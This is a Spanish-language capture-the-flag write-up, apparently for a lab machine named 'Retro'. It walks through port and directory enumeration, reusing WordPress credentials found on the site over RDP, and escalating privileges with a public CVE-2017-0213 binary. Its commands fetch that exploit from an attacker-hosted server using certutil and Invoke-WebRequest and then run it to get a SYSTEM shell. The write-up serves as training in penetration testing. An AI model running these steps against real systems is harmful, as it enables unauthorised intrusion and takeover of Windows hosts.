
### Enumeración

**Escaneo Inicial de Puertos**

Se realizó un escaneo inicial usando `scapot` para identificar puertos abiertos en el objetivo y descubrir posibles vectores de ataque:
```
scapot -t <IP> -m top -b 
```
<img src="/budahacksecurity/uploads/md_images/retro/retro.png" style="max-width:100%; border-radius:8px;">

El escaneo reveló **dos puertos abiertos**:

- `80/tcp` — HTTP
- `3389/tcp` — RDP (Remote Desktop Protocol)


**Enumeración Detallada con Nmap**

Ambos puertos fueron luego enumerados usando scripts NSE de Nmap para recopilar información más profunda sobre los servicios en ejecución, versiones y configuraciones:

```
sudo nmap  -p3389,80 -Pn -n -sSVC --min-rate 5000 10.66.149.222
Deploying root access for bda. Password pls:
Starting Nmap 7.98 ( https://nmap.org ) at 2026-03-25 14:33 -0500
Nmap scan report for 10.66.149.222
Host is up (0.10s latency).

PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: RETROWEB
|   NetBIOS_Domain_Name: RETROWEB
|   NetBIOS_Computer_Name: RETROWEB
|   DNS_Domain_Name: RetroWeb
|   DNS_Computer_Name: RetroWeb
|   Product_Version: 10.0.14393
|_  System_Time: 2026-03-25T19:33:24+00:00
|_ssl-date: 2026-03-25T19:33:29+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=RetroWeb
| Not valid before: 2026-03-24T19:24:31
|_Not valid after:  2026-09-23T19:24:31
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -2s


```

**Hallazgos clave:**

- El servidor web ejecuta **Microsoft IIS 10.0** con el método `TRACE` habilitado, lo cual puede ser explotable mediante Cross-Site Tracing (XST).
- El servicio RDP filtra información sensible a través de la negociación NTLM:
    - **Hostname:** `RetroWeb`
    - **Dominio NetBIOS:** `RETROWEB`
    - **Versión del OS:** `Windows Server 2016 (10.0.14393)`
- El servicio RDP usa un certificado SSL autofirmado válido por 6 meses.


**Descubrimiento de Directorios Ocultos con Gobuster**

Con el fin de identificar rutas y directorios no visibles públicamente, se realizó una enumeración de directorios web usando **Gobuster** con una wordlist de DirBuster:

```bash
gobuster dir -u http://10.66.149.222/ -w /opt/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-small.txt
```


**Descubrimiento de Credenciales en la Aplicación Web**

Al acceder al directorio `/retro`, se identificó una **aplicación web basada en WordPress**. Mediante la inspección manual del contenido publicado del sitio, se lograron obtener tanto el **usuario** como la **contraseña** del panel de administración.

>  Las credenciales se encontraron expuestas directamente dentro del contenido visible de la aplicación, sin requerir técnicas de explotación avanzadas — lo que representa una vulnerabilidad crítica de **divulgación de información sensible**.

<img src="/budahacksecurity/uploads/md_images/retro/retro2.png" style="max-width:100%; border-radius:8px;">



Usando las credenciales obtenidas, se realizó un inicio de sesión exitoso en el panel de administración de WordPress ubicado en:

```
http://10.66.149.222/retro/wp-login.php
```

### Acceder al servidor

**Reutilización de Credenciales — Acceso vía Remote Desktop Protocol**

Dado que el **servicio RDP (puerto 3389)** se encontró expuesto durante la fase inicial de reconocimiento, se probó la reutilización de las credenciales de WordPress obtenidas previamente contra el servicio de escritorio remoto.

El intento de autenticación fue **exitoso**, estableciendo una sesión de escritorio remoto en el sistema objetivo:

```bash
xfreerdp /u:wade /p:parzival /v:10.66.149.222
```



### Escalar Privilegios

**Descargar y Transferir el Exploit**

Dado que el objetivo ejecuta **Windows Server 2016 (Build 10.0.14393)**, se usó el binario precompilado del repositorio público:

**Descargar el ZIP (en tu máquina de ataque):**

```bash
wget https://github.com/WindowsExploits/Exploits/raw/master/CVE-2017-0213/Binaries/CVE-2017-0213_x64.zip
```

**Extraer el binario:**

```bash
unzip CVE-2017-0213_x64.zip
```

Esto produce: `CVE-2017-0213_x64.exe`

**Iniciar un servidor HTTP en la máquina de ataque:**

```bash
python3 -m http.server 8080
```

**Descargar el exploit desde la máquina víctima (sesión RDP como `wade`):**

Abrimos PowerShell en la sesión RDP y ejecutamos:

```powershell
certutil -urlcache -f http://<YOUR_IP>:8080/CVE-2017-0213_x64.exe CVE-2017-0213_x64.exe
```

O alternativamente:


```powershell
Invoke-WebRequest -Uri "http://<YOUR_IP>:8080/CVE-2017-0213_x64.exe" -OutFile "CVE-2017-0213_x64.exe"
```

**Ejecutar el exploit:**

```cmd
.\CVE-2017-0213_x64.exe
```

Si tiene éxito, se abrirá una nueva shell `cmd.exe` con privilegios de **`NT AUTHORITY\SYSTEM`**.

<img src="/budahacksecurity/uploads/md_images/retro/retro3.png" style="max-width:100%; border-radius:8px;">
